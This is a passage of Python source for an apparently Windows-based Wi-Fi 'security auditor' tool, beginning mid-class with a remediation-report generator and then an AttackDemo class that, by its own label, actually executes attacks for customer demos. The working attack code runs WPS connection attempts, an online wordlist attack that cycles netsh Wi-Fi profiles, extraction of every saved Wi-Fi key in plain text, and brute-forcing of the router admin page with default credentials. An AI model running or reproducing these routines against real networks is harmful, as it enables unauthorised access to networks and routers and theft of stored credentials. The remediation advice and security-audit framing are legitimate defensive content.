        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        out.append("╔══════════════════════════════════════════════════════════╗")
        out.append("║         PROFESSIONAL SECURITY REMEDIATION REPORT          ║")
        out.append("╚══════════════════════════════════════════════════════════╝")
        out.append(f"\n  Date: {datetime.now().strftime('%Y-%m-%d %H:%M')}")
        out.append(f"  Network: {ssid}")
        out.append(f"  Authentication: {auth}")
        out.append(f"  Encryption: {encryption}")
        if bssids:
            out.append(f"  Bands: {', '.join(b.get('band','?') for b in bssids)}")

        # --- EXECUTIVE SUMMARY ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n📋 EXECUTIVE SUMMARY\n")
        findings = self._collect_findings(network, all_networks)
        critical = [f for f in findings if f['severity'] == 'CRITICAL']
        high = [f for f in findings if f['severity'] == 'HIGH']
        medium = [f for f in findings if f['severity'] == 'MEDIUM']
        low = [f for f in findings if f['severity'] == 'LOW']

        out.append(f"  Findings: {len(critical)} Critical, {len(high)} High, {len(medium)} Medium, {len(low)} Low")
        if critical:
            out.append(f"\n  🔴 CRITICAL ISSUES REQUIRE IMMEDIATE ATTENTION")

        # --- DETAILED FINDINGS ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n📋 DETAILED FINDINGS & REMEDIATION\n")

        for i, f in enumerate(findings, 1):
            sev = f['severity']
            icon = {'CRITICAL': '🔴', 'HIGH': '🟠', 'MEDIUM': '🟡', 'LOW': '🟢'}.get(sev, '⚪')
            out.append(f"\n  Finding #{i}: [{sev}] {f['title']}")
            out.append(f"  {icon} Severity: {sev}")
            out.append(f"  Description: {f['description']}")
            out.append(f"  Impact: {f['impact']}")
            out.append(f"  Remediation:")
            for step in f['remediation']:
                out.append(f"    → {step}")
            out.append(f"  Effort: {f['effort']}  |  Timeline: {f['timeline']}")

        # --- REMEDIATION ROADMAP ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n🗺️  REMEDIATION ROADMAP\n")

        phases = [
            ("Phase 1: Immediate (0-48 hours)", critical),
            ("Phase 2: Short-term (1-2 weeks)", high),
            ("Phase 3: Medium-term (1 month)", medium),
            ("Phase 4: Ongoing (Quarterly)", low),
        ]
        for phase_name, phase_findings in phases:
            if phase_findings:
                out.append(f"\n  {phase_name}")
                for f in phase_findings:
                    out.append(f"    • {f['title']} [{f['effort']}]")
            else:
                out.append(f"\n  {phase_name}")
                out.append(f"    ✅ No findings in this category")

        # --- COMPLIANCE MAPPING ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n📐 COMPLIANCE MAPPING\n")
        out.append(f"  NIST SP 800-63B: Password & authentication guidelines")
        out.append(f"  OWASP Wireless: Wireless security best practices")
        out.append(f"  PCI DSS v4.0:   Payment card wireless requirements")
        out.append(f"  ISO 27001:      Information security management")
        out.append(f"  CIS Benchmarks: Wireless network hardening")

        # --- COST ESTIMATE ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n💰 EFFORT ESTIMATE\n")
        total_hours = sum(
            {'IMMEDIATE': 2, 'SHORT': 4, 'MEDIUM': 8, 'ONGOING': 2}.get(f['timeline'].upper().split()[0], 4)
            for f in findings
        )
        out.append(f"  Estimated remediation effort: {total_hours} hours")
        out.append(f"  Recommended approach: Phased implementation over 30 days")

        # --- CONTACT ---
        out.append(f"\n{'─'*60}")
        out.append(f"\n📞 NEXT STEPS\n")
        out.append(f"  1. Review this report with your IT team / security consultant")
        out.append(f"  2. Prioritize Critical findings for immediate remediation")
        out.append(f"  3. Schedule quarterly security audits")
        out.append(f"  4. Document all changes made")
        out.append(f"  5. Train users on wireless security best practices")
        out.append(f"\n  Report generated by: Network Security Auditor")
        out.append(f"  Tool: https://github.com/umeshthakral/network-analyzer")

        return '\n'.join(out)

    def _collect_findings(self, network, all_networks):
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])
        ssid = network.get('ssid', '')

        findings = []

        # WEP check
        if 'wep' in auth:
            findings.append({
                'title': 'WEP Encryption Detected',
                'severity': 'CRITICAL',
                'description': 'Network uses WEP encryption which can be cracked in minutes using ARP replay attacks.',
                'impact': 'Complete network compromise within minutes. All traffic visible to attackers.',
                'remediation': [
                    'Log into router admin panel immediately',
                    'Change encryption to WPA2-AES (CCMP) or WPA3',
                    'Set new strong password (16+ random characters)',
                    'Update all client devices to use new encryption',
                ],
                'effort': '2 hours', 'timeline': 'Immediate (24 hours)'
            })

        # Open network
        if 'open' in auth or 'no authentication' in auth:
            findings.append({
                'title': 'Open Network (No Encryption)',
                'severity': 'CRITICAL',
                'description': 'Network has no encryption. All traffic is visible to anyone in range.',
                'impact': 'Complete exposure of all network traffic, credentials, and data.',
                'remediation': [
                    'Enable WPA2-AES or WPA3 encryption immediately',
                    'Set strong password',
                    'Consider implementing captive portal for guest access',
                ],
                'effort': '1 hour', 'timeline': 'Immediate (24 hours)'
            })

        # WPA-TKIP
        if 'wpa' in auth and 'wpa2' not in auth and 'wpa3' not in auth:
            findings.append({
                'title': 'Deprecated WPA-TKIP Encryption',
                'severity': 'HIGH',
                'description': 'WPA-TKIP has known cryptographic weaknesses (Beck-Tews attack).',
                'impact': 'Traffic can be decrypted under certain conditions.',
                'remediation': [
                    'Upgrade to WPA2-AES (CCMP) or WPA3',
                    'Most routers support this - check Wireless Security settings',
                ],
                'effort': '1 hour', 'timeline': 'Short-term (1 week)'
            })

        # WPA2 without PMF
        if 'wpa2' in auth:
            findings.append({
                'title': 'Protected Management Frames (802.11w) Not Verified',
                'severity': 'MEDIUM',
                'description': 'Without PMF, network is vulnerable to deauthentication attacks used to capture WPA handshakes.',
                'impact': 'Attackers can disconnect clients and capture handshakes for offline cracking.',
                'remediation': [
                    'Enable 802.11w (PMF) in router wireless settings',
                    'Set to "Required" or "Capable" mode',
                    'Upgrade to WPA3 where PMF is mandatory',
                ],
                'effort': '30 minutes', 'timeline': 'Medium-term (1 month)'
            })

        # WPA2 upgrade recommendation
        if 'wpa2' in auth and 'wpa3' not in auth:
            findings.append({
                'title': 'Upgrade to WPA3 Recommended',
                'severity': 'LOW',
                'description': 'WPA3 provides SAE (Dragonfly) handshake, forward secrecy, and mandatory PMF.',
                'impact': 'WPA2 is still secure with strong passwords, but WPA3 is more resistant to attacks.',
                'remediation': [
                    'Check if router supports WPA3 (firmware update may add it)',
                    'Enable WPA3-Personal (SAE) in wireless settings',
                    'If not supported, consider router upgrade',
                ],
                'effort': '1 hour', 'timeline': 'Ongoing (Quarterly)'
            })

        # Single band
        if len(bssids) == 1:
            findings.append({
                'title': 'Single Band Operation',
                'severity': 'LOW',
                'description': 'Network operates on only one band, limiting performance and coverage.',
                'impact': 'Reduced performance, more susceptible to interference.',
                'remediation': [
                    'Enable both 2.4GHz and 5GHz bands if supported',
                    'Use band steering to optimize client connections',
                ],
                'effort': '30 minutes', 'timeline': 'Ongoing'
            })

        # SSID-based
        if ssid.lower() in ['default', 'linksys', 'netgear', 'dlink', 'belkin', 'tp-link', 'wireless']:
            findings.append({
                'title': 'Default SSID Name',
                'severity': 'LOW',
                'description': f'Network uses default SSID "{ssid}" which identifies router brand.',
                'impact': 'Makes network easier to target with known exploits.',
                'remediation': ['Change SSID to a unique name without personal information'],
                'effort': '5 minutes', 'timeline': 'Immediate'
            })

        # Similar SSIDs nearby
        similar = [n.get('ssid','') for n in all_networks if n != network and
                   (ssid.lower() in n.get('ssid','').lower() or n.get('ssid','').lower() in ssid.lower())]
        if similar:
            findings.append({
                'title': 'Similar SSIDs Detected Nearby',
                'severity': 'MEDIUM',
                'description': f'Similar networks found: {", ".join(similar[:3])}. Evil twin attack risk.',
                'impact': 'Clients may connect to rogue access point with same/similar name.',
                'remediation': [
                    'Enable 802.11w (PMF) to prevent deauth attacks',
                    'Use WPA3-SAE which validates AP authenticity',
                    'Monitor for unauthorized APs with same SSID',
                ],
                'effort': '1 hour', 'timeline': 'Short-term (2 weeks)'
            })

        return findings


# =============================================================================
# LIVE ATTACK DEMONSTRATIONS - Actually executes attacks for customer demos
# =============================================================================

class AttackDemo:
    def __init__(self, wordlist_manager):
        self.wordlist_manager = wordlist_manager

    def _banner(self, title):
        return f"\n{'═'*60}\n  {title}\n{'═'*60}\n"

    def demo_wps_attack(self, network, log):
        """Live WPS attack demonstration"""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()

        log(self._banner(f"LIVE DEMO: WPS PIN ATTACK on '{ssid}'"))
        log("What we're doing: Attempting to connect via WPS PIN vulnerability\n")

        # Step 1: Check if WPS is available
        log("▶ STEP 1: Scanning for WPS...")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            if ssid.lower() in result.stdout.lower():
                log("   ✅ Network is in range")
            else:
                log("   ❌ Network not found")
                return self._fix_section("WPS", ["Disable WPS in router settings"])
        except:
            pass

        # Step 2: Attempt WPS connection
        log("\n▶ STEP 2: Attempting WPS connection...")
        log("   Running: netsh wlan connect name=\"{}\" wps=yes".format(ssid[:20]))
        try:
            result = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                                  capture_output=True, text=True, timeout=20)
            output = (result.stdout + result.stderr).lower()

            if 'wps' in output:
                log("   🔴 WPS is AVAILABLE on this router!")
                log("   This is the #1 way passwords get stolen")
                log("   A hacker can crack the PIN in 4-10 hours")
                if 'success' in output or 'completed' in output:
                    log("   🎉 WPS CONNECTION SUCCEEDED!")
                    log("   We just connected WITHOUT knowing the password!")
                    return self._fix_section("WPS Attack", [
                        "DISABLE WPS immediately in router admin panel",
                        "Navigate to Wireless > WPS > Disable",
                        "Even push-button WPS should be disabled",
                        "Use WPA3 if supported (no WPS)"
                    ], success=True)
                else:
                    log("   WPS detected but connection not confirmed")
                    return self._fix_section("WPS", [
                        "DISABLE WPS immediately",
                        "Check router admin panel for WPS status"
                    ])
            else:
                log("   ✅ WPS appears disabled - good!")
                log("   This attack vector is blocked")
        except Exception as e:
            log(f"   WPS check: {str(e)[:80]}")

        return self._fix_section("WPS", ["Verify WPS is disabled in router settings"])

    def demo_dictionary_attack(self, network, log):
        """Live dictionary attack demonstration"""
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()

        log(self._banner(f"LIVE DEMO: DICTIONARY ATTACK on '{ssid}'"))
        log("What we're doing: Trying to connect using common passwords\n")

        if 'open' in auth:
            log("   This network has NO password - trivially accessible!")
            return self._fix_section("Open Network", [
                "Enable WPA2-AES or WPA3 encryption immediately",
                "Set a strong password (12+ characters)"
            ], success=True)

        passwords = self.wordlist_manager.get_passwords() if self.wordlist_manager else ["password", "12345678"]
        log(f"▶ STEP 1: Loaded {len(passwords):,} passwords from attack dictionary")

        # Show sample of what we're trying
        log("\n▶ STEP 2: Attempting connections...")
        log(f"   Sample passwords being tried:")
        for pw in passwords[:5]:
            log(f"     • {pw}")
        if len(passwords) > 5:
            log(f"     • ... and {len(passwords)-5} more")

        found = None
        tried = 0
        for pw in passwords:
            if not pw or len(pw) < 8:
                continue
            tried += 1
            if tried % 50 == 0:
                log(f"   Progress: {tried} passwords tried...")

            try:
                profile_xml = f"""<?xml version="1.0"?><WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1"><name>{ssid}</name><SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig><connectionType>ESS</connectionType><connectionMode>auto</connectionMode><MSM><security><authEncryption><authentication>WPA2PSK</authentication><encryption>AES</encryption><useOneX>false</useOneX></authEncryption><sharedKey><keyType>passPhrase</keyType><protected>false</protected><keyMaterial>{pw}</keyMaterial></sharedKey></security></MSM></WLANProfile>"""
                pf = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), f'_nsa_demo_{ssid[:8]}.xml')
                with open(pf, 'w') as f: f.write(profile_xml)
                subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={pf}'], capture_output=True, timeout=10)
                r = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}'], capture_output=True, text=True, timeout=15)
                subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                try: os.remove(pf)
                except: pass

                if 'success' in r.stdout.lower():
                    found = pw
                    break
            except:
                try:
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                except: pass

        if found:
            log(f"\n   🎉 PASSWORD FOUND: '{found}'")
            log(f"   Tried {tried} passwords before finding it")
            log(f"   Time taken: seconds (instant for common passwords)")
            log(f"\n   🔴 YOUR NETWORK IS VULNERABLE!")
            log(f"   Anyone can find this password with a dictionary attack")
            return self._fix_section("Dictionary Attack", [
                "CHANGE password to 12+ random characters immediately",
                "Use uppercase + lowercase + numbers + symbols",
                "Never use dictionary words or personal info",
                "Use a password manager to generate random passwords",
                f"Suggested: Use a password like: {self._gen_strong_pw()}"
            ], success=True)
        else:
            log(f"\n   ✅ Password NOT found in {tried} attempts")
            log(f"   Your password is not in common wordlists")
            log(f"   This is good - but stronger attacks exist with GPU cracking")
            return self._fix_section("Dictionary Attack", [
                "Your password survived basic dictionary attack",
                "Still recommend: 12+ random characters",
                "Use WPA3 for protection against GPU cracking"
            ])

    def demo_extract_passwords(self, network, log):
        """Live saved password extraction demonstration"""
        ssid = network.get('ssid', 'Unknown')

        log(self._banner(f"LIVE DEMO: EXTRACT SAVED PASSWORDS"))
        log(f"Target network: {ssid}")
        log("What we're doing: Extracting WiFi passwords stored on this PC\n")

        log("▶ STEP 1: Listing all saved WiFi profiles...")
        log("   Command: netsh wlan show profiles")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            log(f"   Found {len(profiles)} saved WiFi profiles on this PC:")
            for p in profiles:
                log(f"     • {p}")

            log(f"\n▶ STEP 2: Extracting passwords...")
            log(f"   Command: netsh wlan show profile name=\"SSID\" key=clear")
            log(f"   This shows passwords in PLAIN TEXT!\n")

            found_any = False
            for profile in profiles:
                if ssid.lower() in profile.lower():
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    password = "Not found"
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: password = m.group(1).strip()

                    log(f"   🔴 Network: {profile}")
                    log(f"   🔴 Password: {password}")
                    found_any = True

            if not found_any:
                log(f"   '{ssid}' not saved on this PC")
                # Show other passwords found
                for profile in profiles[:3]:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m:
                                log(f"   Example - {profile}: {m.group(1).strip()}")
                                break

            log(f"\n   🔴 DEMONSTRATION COMPLETE!")
            log(f"   Anyone with access to this PC can see ALL WiFi passwords")
            log(f"   No hacking skills required - just one command!")
            return self._fix_section("Password Extraction", [
                "Use a strong Windows login password",
                "Lock your PC when unattended (Win+L)",
                "Don't let others use your admin account",
                "Consider using a password manager instead of saving WiFi passwords",
                "Regularly audit saved WiFi profiles"
            ], success=True)

        except Exception as e:
            log(f"   Error: {str(e)[:80]}")
            return self._fix_section("Password Extraction", ["Lock your PC", "Use strong Windows password"])

    def demo_router_takeover(self, network, log):
        """Live router admin takeover demonstration"""
        ssid = network.get('ssid', 'Unknown')

        log(self._banner(f"LIVE DEMO: ROUTER ADMIN TAKEOVER"))
        log(f"Target: {ssid}")
        log("What we're doing: Attempting to log into the router with default credentials\n")

        # Find gateway
        log("▶ STEP 1: Finding the router...")
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0':
                        gateway = m.group(1)
                        break
        except: pass

        if not gateway:
            gateway = '192.168.1.1'

        log(f"   Router found at: {gateway}")

        # Try default credentials
        log(f"\n▶ STEP 2: Trying default credentials...")
        creds = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '1234'),
            ('admin', 'jiocentrum'), ('admin', 'password123'),
            ('root', 'admin'), ('admin', ''),
        ]

        for username, password in creds:
            try:
                import base64
                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()
                req = urllib.request.Request(url, headers={
                    'Authorization': f'Basic {auth}',
                    'User-Agent': 'Mozilla/5.0'
                })
                response = urllib.request.urlopen(req, timeout=5)
                content = response.read().decode('utf-8', errors='ignore')[:500].lower()

                if 'login' not in content and 'password' not in content and '401' not in str(response.status):
                    log(f"\n   🎉 ROUTER ACCESSIBLE!")
                    log(f"   Credentials: {username} / {password}")
                    log(f"   🔴 We just logged into your router!")
                    log(f"   From here we can: see WiFi password, change DNS, open ports, etc.")
                    return self._fix_section("Router Takeover", [
                        "CHANGE router admin password immediately",
                        "Use a strong, unique password (not default)",
                        "Change admin username if possible",
                        "Disable remote administration",
                        "Enable login alerts if available",
                        f"Access your router: http://{gateway}"
                    ], success=True)

            except urllib.error.HTTPError as e:
                if e.code == 401:
                    log(f"   Tried {username}/{password}: ❌ Wrong")
                continue
            except:
                continue

        log(f"\n   ✅ Could not access router with default credentials")
        log(f"   Your router admin password is not using defaults - good!")
        return self._fix_section("Router Takeover", [
            "Admin password appears secure",
            "Still recommend: Change periodically",
            "Disable remote administration",
            "Update router firmware"
        ])

    def demo_all_attacks(self, network, all_networks, log):
        """Run all attack demos sequentially"""
        ssid = network.get('ssid', 'Unknown')

        log("╔══════════════════════════════════════════════════════════╗")
        log("║     LIVE ATTACK DEMONSTRATION - ALL ATTACKS               ║")
        log("╚══════════════════════════════════════════════════════════╝")
        log(f"\n  Target: {ssid}")
        log(f"  Date: {datetime.now().strftime('%Y-%m-%d %H:%M')}")
        log(f"  Purpose: Demonstrate real attack vectors and fixes\n")

        demos = [
            ("DEMO 1/4: WPS PIN Attack", self.demo_wps_attack),
            ("DEMO 2/4: Dictionary Attack", self.demo_dictionary_attack),
            ("DEMO 3/4: Password Extraction", self.demo_extract_passwords),
            ("DEMO 4/4: Router Takeover", self.demo_router_takeover),
        ]

        success_count = 0
        for name, demo_func in demos:
            log(f"\n{'▀'*60}")
            log(f"  {name}")
            log(f"{'▀'*60}")
            result = demo_func(network, log)
            if '🎉' in result or '🔴' in result:
                success_count += 1

        # Final summary
        log(f"\n{'═'*60}")
        log(f"\n📊 DEMONSTRATION SUMMARY FOR CUSTOMER\n")
        log(f"  Network: {ssid}")
        log(f"  Attacks Demonstrated: 4")
        log(f"  Successful Attacks: {success_count}/4")

        if success_count > 0:
            log(f"\n  🔴 YOUR NETWORK HAS {success_count} VULNERABILITIES!")
            log(f"\n  We demonstrated that an attacker can:")
            if success_count >= 3:
                log(f"  • Access your network without knowing the password")
                log(f"  • Extract passwords from your devices")
                log(f"  • Take over your router")
            log(f"\n  ✅ WE CAN FIX THIS:")
            log(f"  Our security service will patch all {success_count} vulnerabilities")
            log(f"  and implement ongoing monitoring to keep you secure.")
        else:
            log(f"\n  🟢 No immediate vulnerabilities found!")
            log(f"  Your network has basic security in place.")
            log(f"  We recommend regular audits and WPA3 upgrade.")

        return ""

    def _fix_section(self, attack_name, fixes, success=False):
        out = []
        out.append(f"\n{'─'*50}")
        if success:
            out.append(f"\n🔴 ATTACK SUCCEEDED: {attack_name}")
            out.append(f"\n📋 REMEDIATION - Here's how we fix this:")
        else:
            out.append(f"\n📋 {attack_name} - Recommendations:")
        for i, fix in enumerate(fixes, 1):
            out.append(f"  {i}. {fix}")
        out.append(f"\n💼 Our security service can implement all fixes for you.")
        return '\n'.join(out)

    def _gen_strong_pw(self):
        import random, string
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
        return ''.join(random.choice(chars) for _ in range(16))


def main():
    root = tk.Tk()
    app = NetworkSecurityAuditor(root)
    root.mainloop()

if __name__ == "__main__":
    main()